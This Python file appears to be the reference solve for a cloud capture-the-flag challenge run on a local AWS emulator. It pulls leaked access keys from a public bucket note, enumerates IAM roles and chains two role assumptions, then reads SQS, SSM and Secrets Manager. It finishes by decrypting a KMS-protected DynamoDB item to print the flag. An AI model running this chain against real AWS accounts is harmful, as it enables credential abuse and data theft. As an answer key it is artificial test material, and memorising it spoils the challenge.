"""Reference solve for 'Are You an Artichect ?'.

Walks the scattered deployment from the public note, through IAM discovery
and two role hops, to the KMS ciphertext hidden in a DynamoDB item.
Pure stdlib: no boto3.
"""

import base64
import hashlib
import hmac
import json
import os
import re
import sys
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from datetime import datetime, timezone

BASE_URL = (
    sys.argv[1]
    if len(sys.argv) > 1
    else os.environ.get("BASE_URL", "http://127.0.0.1:8080")
).rstrip("/")

REGION = "us-east-1"
BUCKET = "blueprint"
HANDOFF_KEY = "handoff.txt"
USER_NAME = "intern"
IAM_VERSION = "2010-05-08"
STS_VERSION = "2011-06-15"

# Floci dispatches JSON-protocol services by content-type version.
CONTENT_TYPE = {
    "sqs": "application/x-amz-json-1.0",
    "dynamodb": "application/x-amz-json-1.0",
    "ssm": "application/x-amz-json-1.1",
    "secretsmanager": "application/x-amz-json-1.1",
    "kms": "application/x-amz-json-1.1",
}


def _local(tag: str) -> str:
    return tag.rsplit("}", 1)[-1]


def _nodes(root, name: str):
    return [node for node in root.iter() if _local(node.tag) == name]


def _node(root, name: str):
    found = _nodes(root, name)
    if not found:
        raise SystemExit(f"missing XML element: {name}")
    return found[0]


def _text(root, name: str) -> str:
    return _node(root, name).text or ""


def _sign(key: bytes, message: str) -> bytes:
    return hmac.new(key, message.encode(), hashlib.sha256).digest()


def _signing_key(secret_key: str, date: str, service: str) -> bytes:
    key = _sign(("AWS4" + secret_key).encode(), date)
    key = _sign(key, REGION)
    key = _sign(key, service)
    return _sign(key, "aws4_request")


def signed_request(
    method: str,
    path: str,
    body: bytes,
    service: str,
    access_key: str,
    secret_key: str,
    session_token: str | None = None,
    target: str | None = None,
    s3: bool = False,
    content_type: str = "application/x-amz-json-1.0",
) -> str:
    """Send a SigV4-signed request through the gateway."""
    host = urllib.parse.urlsplit(BASE_URL + path).netloc
    now = datetime.now(timezone.utc)
    amz_date = now.strftime("%Y%m%dT%H%M%SZ")
    date = now.strftime("%Y%m%d")
    payload_hash = hashlib.sha256(body).hexdigest()

    headers = {"host": host, "x-amz-date": amz_date}
    if s3:
        headers["x-amz-content-sha256"] = payload_hash
    elif target:
        headers["x-amz-target"] = target
        headers["content-type"] = content_type
    else:
        headers["content-type"] = "application/x-www-form-urlencoded"
    if session_token:
        headers["x-amz-security-token"] = session_token

    canonical_headers = "".join(
        f"{name}:{headers[name].strip()}\n" for name in sorted(headers)
    )
    signed_headers = ";".join(sorted(headers))
    canonical_request = "\n".join(
        [method, path, "", canonical_headers, signed_headers, payload_hash]
    )
    scope = f"{date}/{REGION}/{service}/aws4_request"
    string_to_sign = "\n".join([
        "AWS4-HMAC-SHA256",
        amz_date,
        scope,
        hashlib.sha256(canonical_request.encode()).hexdigest(),
    ])
    key = _signing_key(secret_key, date, service)
    signature = hmac.new(key, string_to_sign.encode(), hashlib.sha256).hexdigest()

    wire = {"Host": host, "X-Amz-Date": amz_date}
    if s3:
        wire["X-Amz-Content-Sha256"] = payload_hash
    elif target:
        wire["X-Amz-Target"] = target
        wire["Content-Type"] = headers["content-type"]
    else:
        wire["Content-Type"] = headers["content-type"]
    if session_token:
        wire["X-Amz-Security-Token"] = session_token
    wire["Authorization"] = (
        f"AWS4-HMAC-SHA256 Credential={access_key}/{scope}, "
        f"SignedHeaders={signed_headers}, Signature={signature}"
    )

    request = urllib.request.Request(
        BASE_URL + path, data=body if body else None, headers=wire, method=method
    )
    with urllib.request.urlopen(request, timeout=20) as response:
        return response.read().decode()


def fetch(path: str) -> str:
    with urllib.request.urlopen(BASE_URL + path, timeout=20) as response:
        return response.read().decode()


def form_call(action: str, ak: str, sk: str, version: str, token=None, **params):
    body = urllib.parse.urlencode({"Action": action, "Version": version, **params}).encode()
    service = "iam" if version == IAM_VERSION else "sts"
    return ET.fromstring(signed_request("POST", "/", body, service, ak, sk, token))


def json_call(service: str, target: str, payload: dict, ak: str, sk: str, token=None):
    body = json.dumps(payload).encode()
    return json.loads(signed_request(
        "POST", "/", body, service, ak, sk, token,
        target=target, content_type=CONTENT_TYPE[service],
    ))


def statement_resources(document: dict) -> list[str]:
    statement = document["Statement"]
    if isinstance(statement, dict):
        statement = [statement]
    values = []
    for item in statement:
        value = item.get("Resource", [])
        if isinstance(value, str):
            value = [value]
        values.extend(value)
    return values


def role_document(name: str, ak: str, sk: str) -> dict:
    root = form_call("GetRole", ak, sk, IAM_VERSION, RoleName=name)
    encoded = _text(root, "AssumeRolePolicyDocument")
    return json.loads(urllib.parse.unquote(encoded))


def inline_policy_resources(name: str, ak: str, sk: str) -> list[str]:
    root = form_call("ListRolePolicies", ak, sk, IAM_VERSION, RoleName=name)
    container = _node(root, "PolicyNames")
    names = [
        node.text for node in container
        if _local(node.tag) in {"member", "PolicyName"}
    ]
    resources = []
    for policy_name in names:
        root = form_call(
            "GetRolePolicy", ak, sk, IAM_VERSION,
            RoleName=name, PolicyName=policy_name,
        )
        encoded = _text(root, "PolicyDocument")
        resources.extend(statement_resources(json.loads(urllib.parse.unquote(encoded))))
    return resources


def assume_role(role_arn: str, ak: str, sk: str, token=None) -> dict:
    root = form_call(
        "AssumeRole", ak, sk, STS_VERSION, token,
        RoleArn=role_arn, RoleSessionName="archect-review",
    )
    creds = _node(root, "Credentials")
    return {
        name: _text(creds, name)
        for name in ("AccessKeyId", "SecretAccessKey", "SessionToken")
    }


def main() -> None:
    note = fetch(f"/{BUCKET}/{HANDOFF_KEY}")
    ak = re.search(r"AWS_ACCESS_KEY_ID\s*=\s*(\S+)", note).group(1)
    sk = re.search(r"AWS_SECRET_ACCESS_KEY\s*=\s*(\S+)", note).group(1)

    roles_root = form_call("ListRoles", ak, sk, IAM_VERSION)
    role_arns = {}
    for member in _nodes(roles_root, "member"):
        names = _nodes(member, "RoleName")
        arns = _nodes(member, "Arn")
        if names and arns:
            role_arns[names[0].text] = arns[0].text

    # The first role is the one whose trust policy names the leaked account.
    staging = next(
        (name for name in role_arns if USER_NAME in json.dumps(role_document(name, ak, sk))),
        None,
    )
    if not staging:
        raise SystemExit("no role trusts the leaked account")

    # The queue points at the parameter store entry.
    queues = json_call("sqs", "AmazonSQS.ListQueues", {}, ak, sk)
    queue_url = queues["QueueUrls"][0]
    json_call("sqs", "AmazonSQS.ReceiveMessage", {
        "QueueUrl": queue_url, "MaxNumberOfMessages": 1,
    }, ak, sk)

    params = json_call("ssm", "AmazonSSM.DescribeParameters", {}, ak, sk)
    param_name = params["Parameters"][0]["Name"]
    manifest_name = json_call(
        "ssm", "AmazonSSM.GetParameter", {"Name": param_name}, ak, sk
    )["Parameter"]["Value"]
    secret_name = json.loads(manifest_name)["secret"]

    a = assume_role(role_arns[staging], ak, sk)

    manifest = json_call(
        "secretsmanager", "secretsmanager.GetSecretValue",
        {"SecretId": secret_name},
        a["AccessKeyId"], a["SecretAccessKey"], a["SessionToken"],
    )
    where = json.loads(manifest["SecretString"])

    # The staging role's own policy names the only role it can hand off to.
    release_arn = next(
        (r for r in inline_policy_resources(staging, ak, sk) if ":role/" in r),
        None,
    )
    if not release_arn:
        raise SystemExit("the staging role cannot hand off")
    release_name = release_arn.rsplit("/", 1)[-1]
    if release_name not in role_arns:
        role_arns[release_name] = release_arn

    b = assume_role(
        role_arns[release_name],
        a["AccessKeyId"], a["SecretAccessKey"], a["SessionToken"],
    )

    item = json_call(
        "dynamodb", "DynamoDB_20120810.GetItem",
        {"TableName": where["table"], "Key": {"pk": {"S": where["pk"]}}},
        b["AccessKeyId"], b["SecretAccessKey"], b["SessionToken"],
    )
    ciphertext = base64.b64decode(item["Item"]["payload"]["S"])
    plaintext = json_call(
        "kms", "TrentService.Decrypt",
        {"CiphertextBlob": base64.b64encode(ciphertext).decode()},
        b["AccessKeyId"], b["SecretAccessKey"], b["SessionToken"],
    )
    print(base64.b64decode(plaintext["Plaintext"]).decode().strip())


if __name__ == "__main__":
    main()
